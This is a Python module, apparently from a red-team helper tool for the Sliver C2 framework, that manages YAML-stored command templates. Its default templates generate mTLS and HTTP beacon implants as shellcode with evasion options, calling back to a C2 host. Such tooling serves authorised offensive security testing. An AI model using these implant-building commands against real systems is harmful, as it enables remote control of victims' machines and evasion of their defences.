"""Profile command templates stored in ~/.config/NotSliver/profile_templates.yaml.

Each template is a reusable Sliver profile command with placeholders:
  {c2}   - C2 address (e.g. 192.168.1.10:443)
  {name} - Profile name (also used for --save filename)

Templates are stored as a YAML list of dicts with keys: name, command.
"""

import logging
from pathlib import Path

import yaml

from .config_file import CONFIG_DIR

logger = logging.getLogger(__name__)

TEMPLATES_FILE = CONFIG_DIR / "profile_templates.yaml"

_DEFAULT_TEMPLATES = [
    {
        "name": "mTLS Beacon (shellcode)",
        "default_name": "mtls-beacon",
        "command": (
            "profiles new beacon --mtls {c2}"
            " --format shellcode --evasion"
            " --shellcode-encoder none --shellcode-bypass 1 --shellcode-entropy 3"
            " --seconds 5 --jitter 3 --arch amd64"
            " --save ~/cyber/postex-tools/payloads/{name}.bin {name}"
        ),
    },
    {
        "name": "HTTP Beacon (shellcode)",
        "default_name": "http-beacon",
        "command": (
            "profiles new beacon --http {c2}"
            " --format shellcode --evasion"
            " --shellcode-encoder none --shellcode-bypass 1 --shellcode-entropy 3"
            " --seconds 5 --jitter 3 --arch amd64"
            " --save ~/cyber/postex-tools/payloads/{name}.bin {name}"
        ),
    },
]


def _load_raw() -> list:
    if not TEMPLATES_FILE.exists():
        return []
    try:
        with open(TEMPLATES_FILE, "r") as f:
            data = yaml.safe_load(f)
        if isinstance(data, list):
            return data
        return []
    except Exception as e:
        logger.warning(f"Failed to read profile templates: {e}")
        return []


def _save_raw(templates: list) -> None:
    try:
        CONFIG_DIR.mkdir(parents=True, exist_ok=True)
        with open(TEMPLATES_FILE, "w") as f:
            yaml.dump(templates, f, default_flow_style=False, sort_keys=False)
    except Exception as e:
        logger.warning(f"Failed to write profile templates: {e}")


def load_templates() -> list:
    """Return all profile templates, seeding defaults if the file doesn't exist."""
    templates = _load_raw()
    if not templates and not TEMPLATES_FILE.exists():
        _save_raw(_DEFAULT_TEMPLATES)
        return list(_DEFAULT_TEMPLATES)

    # Backfill default_name from built-in defaults for matching templates
    defaults_by_name = {d["name"]: d for d in _DEFAULT_TEMPLATES}
    dirty = False
    for t in templates:
        if "default_name" not in t and t.get("name") in defaults_by_name:
            t["default_name"] = defaults_by_name[t["name"]]["default_name"]
            dirty = True
    if dirty:
        _save_raw(templates)

    return templates


def save_template(name: str, command: str) -> None:
    """Add or update a template by name."""
    templates = _load_raw()
    for t in templates:
        if t.get("name") == name:
            t["command"] = command
            _save_raw(templates)
            return
    templates.append({"name": name, "command": command})
    _save_raw(templates)


def delete_template(name: str) -> bool:
    """Delete a template by name. Returns True if found and deleted."""
    templates = _load_raw()
    before = len(templates)
    templates = [t for t in templates if t.get("name") != name]
    if len(templates) < before:
        _save_raw(templates)
        return True
    return False


def render_template_command(command: str, c2: str, name: str) -> str:
    """Replace {c2} and {name} placeholders in a template command."""
    return command.replace("{c2}", c2).replace("{name}", name)
